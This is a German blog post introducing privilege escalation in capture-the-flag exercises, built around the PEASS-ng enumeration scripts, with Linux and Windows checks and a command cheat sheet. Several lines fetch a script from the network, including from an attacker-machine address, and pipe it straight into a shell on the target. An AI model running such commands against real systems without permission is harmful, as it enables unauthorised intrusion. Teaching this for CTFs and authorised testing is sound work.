---
title: "Privilege Escalation 🪜"
date: 2026-12-26T14:20:35+01:00
draft: false
hideLastModified: true
keepImageRatio: true
summaryImage: "img/privilege_escalation.jpg"
summary: "Vom ersten Shell-Zugang zu root. Ein Überblick über Privilege Escalation in CTFs, mit PEASS-ng als wichtigstem Helfer."
showInMenu: false
tags: ["Hacking", "CTF"]
---

In einem CTF ist die erste Shell selten das Ende.
Meistens landet man als unprivilegierter Benutzer wie `www-data` auf dem System, und das eigentliche Ziel heißt `root` beziehungsweise `SYSTEM`.
Der Weg dorthin ist die **Privilege Escalation**, oft kurz **PrivEsc**.

{{< notificationBlue >}}
Disclaimer vorab: Dieser Post handelt von Hacking-Techniken, die ausschließlich für Bildungszwecke, Schulungen und legale Penetrationstests bestimmt sind. Wendet sie nur auf Systemen an, die euch gehören oder für die ihr eine Erlaubnis habt.
{{< /notificationBlue >}}

## Die Idee 💡

Privilege Escalation bedeutet, von wenigen Rechten zu mehr Rechten zu kommen.
Man unterscheidet zwei Richtungen:

- **Horizontal**: Man wechselt zu einem anderen Benutzer mit ähnlichen Rechten, zum Beispiel um an dessen Dateien zu kommen.
- **Vertikal**: Man verschafft sich höhere Rechte, am Ende also `root` oder `SYSTEM`.

Der Schlüssel ist fast immer **Enumeration**: Man sammelt so viele Informationen über das System wie möglich und sucht darin nach dem einen Fehler, der zu mehr Rechten führt.
Genau diese Fleißarbeit nimmt einem PEASS-ng ab.

## PEASS-ng 🐧🪟

[PEASS-ng](https://github.com/peass-ng/PEASS-ng/tree/master) (Privilege Escalation Awesome Scripts SUITE) ist das wohl bekannteste Werkzeug dafür.
Es prüft automatisch Hunderte bekannter Fehlkonfigurationen und hebt verdächtige Funde farblich hervor.
Die Suite besteht aus zwei Teilen:

- **LinPEAS** für Linux.
- **WinPEAS** für Windows.

Die fertigen Skripte liegen bei den [Releases](https://github.com/peass-ng/PEASS-ng/releases/latest).

### LinPEAS

Am einfachsten lädt man LinPEAS direkt auf das Zielsystem und führt es aus:

{{< codeWide language="bash" line-numbers="false" >}}
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
{{< /codeWide >}}

Oft hat das Ziel aber keinen Internetzugang. Dann lädt man das Skript auf die eigene Maschine, stellt es über einen kleinen Webserver bereit und holt es von dort:

{{< codeWide language="bash" line-numbers="false" >}}
# Auf der Angreifer-Maschine
wget https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh
python3 -m http.server 8000

# Auf dem Ziel
curl 10.10.14.1:8000/linpeas.sh | sh
{{< /codeWide >}}

Wer nichts auf die Platte schreiben will, pipet es direkt in die Shell, wie oben. Das bleibt nur im Arbeitsspeicher.

LinPEAS markiert Funde nach Wahrscheinlichkeit. **Rot/Gelb** bedeutet laut Legende eine sehr wahrscheinliche Lücke, dort schaut man zuerst hin.

### WinPEAS

Auf Windows nutzt man WinPEAS. Es gibt eine `.exe` und eine `.bat`:

{{< codeWide language="bash" line-numbers="false" >}}
winpeas.exe
{{< /codeWide >}}

## Worauf man selbst achtet 🔎

PEASS-ng ist stark, aber es hilft, die typischen Wege zu kennen, damit man die Ausgabe einordnen kann.

### Linux

- **SUID-Binaries**: Programme, die mit den Rechten des Eigentümers laufen. Mit `find / -perm -4000 2>/dev/null` findet man sie. Ob eine davon ausnutzbar ist, verrät [GTFOBins](https://gtfobins.github.io/).
- **sudo-Rechte**: `sudo -l` zeigt, was man ohne Passwort als anderer Benutzer ausführen darf.
- **Cronjobs**: Regelmäßig laufende Skripte, besonders wenn man sie bearbeiten darf.
- **Capabilities**: `getcap -r / 2>/dev/null`.
- **Kernel-Version**: `uname -a`. Ein alter Kernel ist manchmal für einen fertigen Exploit anfällig.

### Windows

- **Dienste**: Falsch gesetzte Rechte oder ein nicht in Anführungszeichen gesetzter Pfad (`unquoted service path`).
- **Token-Privilegien**: `whoami /priv`. Rechte wie `SeImpersonatePrivilege` führen über die "Potato"-Exploits zu SYSTEM.
- **Gespeicherte Zugangsdaten** und Passwörter in Dateien.

Eine sehr gute, geordnete Referenz zu all diesen Wegen ist [HackTricks](https://book.hacktricks.xyz/).

## Vorgehen in der Praxis 🧭

1. Eine stabile Shell besorgen, am besten eine [vollwertige TTY](https://book.hacktricks.xyz/generic-methodologies-and-resources/shells/full-ttys).
2. Schnelle manuelle Checks: `id`, `sudo -l`, `uname -a`.
3. PEASS-ng laufen lassen und die roten Funde zuerst prüfen.
4. Einen konkreten Fund verifizieren, zum Beispiel über GTFOBins.
5. Ausnutzen und als neuer Benutzer die nächste Enumeration starten.

## Spickzettel 📝

| Befehl | Zweck |
| --- | --- |
| `curl …/linpeas.sh \| sh` | LinPEAS direkt ausführen |
| `winpeas.exe` | WinPEAS unter Windows |
| `sudo -l` | Erlaubte sudo-Befehle |
| `find / -perm -4000 2>/dev/null` | SUID-Binaries finden |
| `getcap -r / 2>/dev/null` | Capabilities finden |
| `uname -a` | Kernel-Version |
| `whoami /priv` | Token-Privilegien (Windows) |

Die wichtigste Erkenntnis: PrivEsc ist zu 90 % gründliche Enumeration. PEASS-ng erledigt den Großteil davon, man muss die Funde nur noch richtig lesen. 🚩
